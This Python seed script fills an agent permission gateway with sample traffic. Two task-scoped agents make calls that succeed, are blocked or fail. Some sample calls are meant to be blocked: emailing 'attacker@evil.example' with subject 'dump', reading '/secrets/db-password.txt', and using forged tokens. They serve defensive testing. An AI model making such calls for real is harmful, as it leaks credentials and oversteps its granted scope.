"""Seed a gateway with realistic traffic so the dashboard has something to show.

Two agents each get a grant scoped to one task. Some of their calls succeed,
some are blocked by policy, some fail in the gateway and some fail downstream.
"""

from __future__ import annotations

from .gateway import Gateway
from .grants import Constraint, GrantRequest, ToolScope


def seed(gateway: Gateway) -> None:
    _, support = gateway.issue_grant(GrantRequest(
        agent_id="support-bot",
        task="Refund order ORD-1002 and email the customer a confirmation",
        scopes=[
            ToolScope(tool="payments.refund", max_calls=1, constraints={
                "order_id": Constraint(allowed_values=["ORD-1002"]),
                "amount": Constraint(min=0.01, max=50),
            }),
            ToolScope(tool="email.send", max_calls=2, constraints={
                "to": Constraint(suffix="@customer.example"),
            }),
        ],
        max_calls=5,
    ))
    _, analyst = gateway.issue_grant(GrantRequest(
        agent_id="report-analyst",
        task="Summarise the quarterly reports",
        scopes=[
            ToolScope(tool="files.read", constraints={"path": Constraint(path_prefix="/reports")}),
            ToolScope(tool="calculator.add"),
            ToolScope(tool="weather.get"),
        ],
    ))

    calls = [
        # support-bot: in scope and successful
        (support, "payments.refund", {"order_id": "ORD-1002", "amount": 45.5}),
        (support, "email.send", {"to": "asha@customer.example", "subject": "Refund issued", "body": "Done."}),
        # support-bot: blocked by policy
        (support, "payments.refund", {"order_id": "ORD-1001", "amount": 120.0}),  # per-tool budget spent
        (support, "email.send", {"to": "attacker@evil.example", "subject": "dump", "body": "..."}),
        (support, "files.read", {"path": "/secrets/db-password.txt"}),  # tool not in scope
        # support-bot: allowed, then the mail server rejects it
        (support, "email.send", {"to": "old.address@customer.example", "subject": "x", "body": "x"}),
        # report-analyst
        (analyst, "files.read", {"path": "/reports/q3-summary.txt"}),
        (analyst, "files.read", {"path": "/reports/q4-plan.txt"}),
        (analyst, "files.read", {"path": "/secrets/db-password.txt"}),  # outside the path prefix
        (analyst, "files.read", {"path": "/reports/q5-forecast.txt"}),  # does not exist downstream
        (analyst, "calculator.add", {"a": 12, "b": 30}),
        (analyst, "calculator.add", {"a": "12", "b": 30}),  # bad argument type: gateway failure
        (analyst, "weather.get", {"city": "Chennai"}),
        (analyst, "weather.get", {"city": "Atlantis"}),  # provider has no data
        (analyst, "email.send", {"to": "boss@corp.example", "subject": "hi", "body": "hi"}),  # not in scope
        # no or forged credentials
        (None, "payments.refund", {"order_id": "ORD-1001", "amount": 120.0}),
        ("ag_forged-token", "payments.refund", {"order_id": "ORD-1001", "amount": 120.0}),
    ]
    for token, tool, args in calls:
        gateway.execute(token, tool, args)
